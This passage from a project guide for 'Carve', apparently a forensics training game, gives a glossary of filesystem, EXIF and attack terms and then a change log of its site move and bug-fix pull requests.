| Decoy | A file that looks suspicious (deleted, hidden, a photo) but is innocent. Tagging one costs 3 points and lowers precision |
| DOS date/time | ZIP's timestamp format: local wall clock, no timezone, 2-second resolution |
| Double extortion | Ransomware that steals data before encrypting it, then threatens to publish it |
| Dropper | A script or binary that installs or runs the attacker's payload (`upd.sh`) |
| EOI / SOI | JPEG end-of-image (`FF D9`) and start-of-image (`FF D8`) markers |
| Epoch (Unix time) | Seconds since 1970-01-01 00:00:00 UTC. Bash writes `#<epoch>` above each command when `HISTTIMEFORMAT` is set |
| Evidence board | The Evidence tab: tagged items as sortable cards with a chosen time each |
| EXIF | Metadata embedded in JPEGs (camera, times, GPS), stored as TIFF IFDs |
| $FILE_NAME ($FN) | NTFS attribute holding the name, parent and a second set of timestamps maintained by the filesystem; in CarveFS, `fnB`/`fnM` plus the stored name and parent |
| GPSDateTime | `GPSDateStamp` + `GPSTimeStamp`: satellite time of the fix, always UTC |
| HISTTIMEFORMAT | Bash variable that makes the history file record a timestamp line before each command |
| icat / istat / fls / blkls | Sleuth Kit tools Carve imitates: read an inode's content, show an inode's metadata, list file names including deleted ones, list unallocated blocks |
| IFD | Image File Directory: a TIFF table of tagged values |
| Inode | The metadata record for a file: type, flags, size, times, block pointers (and in CarveFS, name and parent) |
| Isolate | One running instance of a Worker; in-memory state is per isolate |
| Kendall concordance | Fraction of item pairs placed in the same relative order as the truth; Carve's order score |
| Locator | How an evidence item is recovered: `{path}` (an inode, live or deleted), `{carve}` (wiped inode, carve unallocated space), `{embedded}` (hidden inside a live file) |
| MACB | Modified, Accessed, Changed (metadata change, or deletion in CarveFS), Born (created) |
| Magic bytes / signature | Fixed bytes at the start (or end) of a format, e.g. `%PDF-`, `PK 03 04` |
| Neutral file | A file that is neither evidence nor decoy; tagging it does nothing |
| OffsetTimeOriginal | EXIF tag with the local UTC offset for DateTimeOriginal, e.g. `+01:00` |
| Orphan file | A deleted file whose parent chain cannot be rebuilt; shown under `$OrphanFiles/` |
| Partial recovery / reallocation | Some of a deleted file's blocks now belong to a new file, so `icat` returns a mix of old and new data (`(realloc)`) |
| Precision | `10 × found / flagged`: how much of what you tagged (among known items) was evidence |
| Slack space | Bytes between the end of a file's data and the end of its last block; may hold older data |
| $STANDARD_INFORMATION ($SI) | NTFS attribute with the user-visible MACB times; modifiable by user-mode tools, hence forgeable |
| Superblock | The filesystem header: magic, geometry, label |
| Timestomping | Forging file timestamps (here, $SI B/M/A) to mislead a timeline |
| Tolerance | `W.tolerance` = 60 s: how close a chosen time must be |
| Unallocated space | Blocks the bitmap marks free; where deleted and wiped data lingers until overwritten |
| Wipe (CarveFS op) | Unlink plus zeroing the inode, leaving data only in unallocated space |
| BST | British Summer Time, UTC+1 (London in April 2025) |
| Pages Functions | Cloudflare's serverless functions deployed with a Pages site, under `functions/` |
| Workers KV | Cloudflare's eventually consistent key-value store; here the `LEADERBOARD` namespace |
| Workers AI | Cloudflare-hosted models callable through the `AI` binding; the mentor's fallback |
| OpenRouter | An API gateway to many LLMs that reports per-call cost; the mentor's primary path |
| CSP | Content-Security-Policy header limiting where scripts, styles, images and connections may come from |
| Fail open | On an infrastructure error, allow the action rather than block it (Carve's counters and rate limits) |

---

## 22. Change log

| Date | Change | Details |
|---|---|---|
| 2026-11-28 | **Move to carve-forensics.pages.dev** | Commit `7858f33` ("Move the site to carve-forensics.pages.dev"), merged as `dd92af2` (pull request #1, branch `chore/carve-forensics-url`). `wrangler.jsonc` `name` became `carve-forensics`, and `README.md` and `CLAUDE.md` point at the new URL. Reason: `carve` was taken as a pages.dev subdomain, so the original project had the random `carve-a3h` suffix. The new project binds the same `LEADERBOARD` KV namespace and AI binding, so the leaderboard and hint counters carried over; `carve-a3h.pages.dev` now serves only a `_redirects` file that 301s every path to the same path on the new host |
| 2026-11-28 | **Add DOCS.md** | This preparation guide: pitch, requirement map, architecture, CarveFS byte layout, formats, carving, terminal reference, full case solutions, scoring with worked examples, backend and security model, UI, testing, operations, demo script, Q&A, limitations and glossary |
| 2026-11-28 | **Home: sticky section nav and full case files** | Pull request #2. The case list became full case files (number, difficulty, image name and size, whole brief, objectives, skills); a sticky nav renders from a `SECTIONS` list |
| 2026-11-28 | **Home: live block map of each case image** | Pull request #3. "Inside the image": `BlockMap` classifies all 512 blocks of each image from the bitmap and inode pointers (live, deleted-but-intact, reallocated, residue, empty), next to what each layer leaves for an examiner |
| 2026-11-28 | **Home: techniques section** | Pull request #4. Nine techniques, three per case, each with its command, written so they teach without spoiling |
| 2026-11-28 | **Fix tagging wiping the terminal session** | Pull request #5. `ctx` depended on `tags.length`, so each tag rebuilt the terminal with cwd `/` and an empty `/recovered` |
| 2026-11-28 | **Terminal: single echo, stop trapping Tab and shortcuts** | Pull request #6. Typed lines were echoed twice; the keydown handler pulled Tab, Shift+Tab and Ctrl chords into the terminal |
| 2026-11-28 | **Mentor: charge only answered questions, never the debrief** | Pull request #7. Every posted score was 2 below the screen. Also: malformed body lists ignored, `MENTOR_DAILY_USD="0"` honoured, and `src/functions.test.ts` added |
| 2026-11-28 | **Results: fix the inverted debrief summary** | Pull request #8. The wrong-field and wrong-time branches were swapped in the text sent to the AI |
| 2026-11-28 | **Hints: no double reveal, keep the text, recover from a stale counter** | Pull request #9. Out-of-order requests are a 409 with `seen`; the client catches up in order; hint text is saved; the daily cap counts new reveals only |
| 2026-11-28 | **Leaderboard: names, KV errors, runs below the top 20** | Pull request #10. `cleanName()` (NFC, combining marks), 400 for empty names, guarded KV reads that never wipe the board, a message for runs below the top 20 |
| 2026-11-28 | **Shell edge cases and unzip on appended zips** | Pull request #11. Bundled flags, `fls` on files, `icat` names, numeric argument checks, `date -d @`, `unzip -p` usage, appended zips reported as not a zip |
| 2026-11-28 | **Evidence board: manual time can be typed** | Pull request #12. A draft value while focused instead of the parsed time |
| 2026-11-28 | **Count every mentor question** | Pull request #13. A persisted `asked` counter replaced the 20-turn chat length |
| 2026-11-28 | **Copy fixes** | Pull request #14. The "icat 4" example, the phone preview header, the Retry warning about server-side help counters, a duplicate comment |
| 2026-11-28 | **Mentor: real paths and inodes in the answer key** | Pull request #15. `Loaded.inoOf` and `howToGet()` replace the `old-history` alias |
| 2026-11-28 | **Home details, docs and the last fixes** | Branch `feat/home-details-docs-and-fixes`, merged as one pull request. Builder cursor and missing-path fixes, the Explorer map, revalidating case images, stale comments and copy; the command reference, case flow and full scoring with a worked example, FAQ, footer, link-preview tags; README, CLAUDE.md and this guide brought up to date |
